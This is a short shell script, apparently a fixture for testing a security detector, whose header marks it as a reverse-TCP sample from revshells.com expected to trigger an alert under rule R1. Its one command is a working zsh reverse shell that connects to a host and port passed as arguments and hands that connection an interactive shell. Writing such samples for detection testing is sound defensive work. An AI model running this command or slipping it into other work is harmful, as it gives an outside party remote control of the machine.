#!/bin/sh
# @file zsh-ztcp.sh
# @brief Zsh connects with its own TCP module and starts another zsh on the connection.
# @author Santiago Caicedo
#
# source: revshells.com, zsh
# mode: reverse-tcp
# needs: zsh
# expect: alert
# rule: R1
# severity: critical

exec zsh -c "zmodload zsh/net/tcp && ztcp $1 $2 && zsh >&\$REPLY 2>&\$REPLY 0>&\$REPLY"
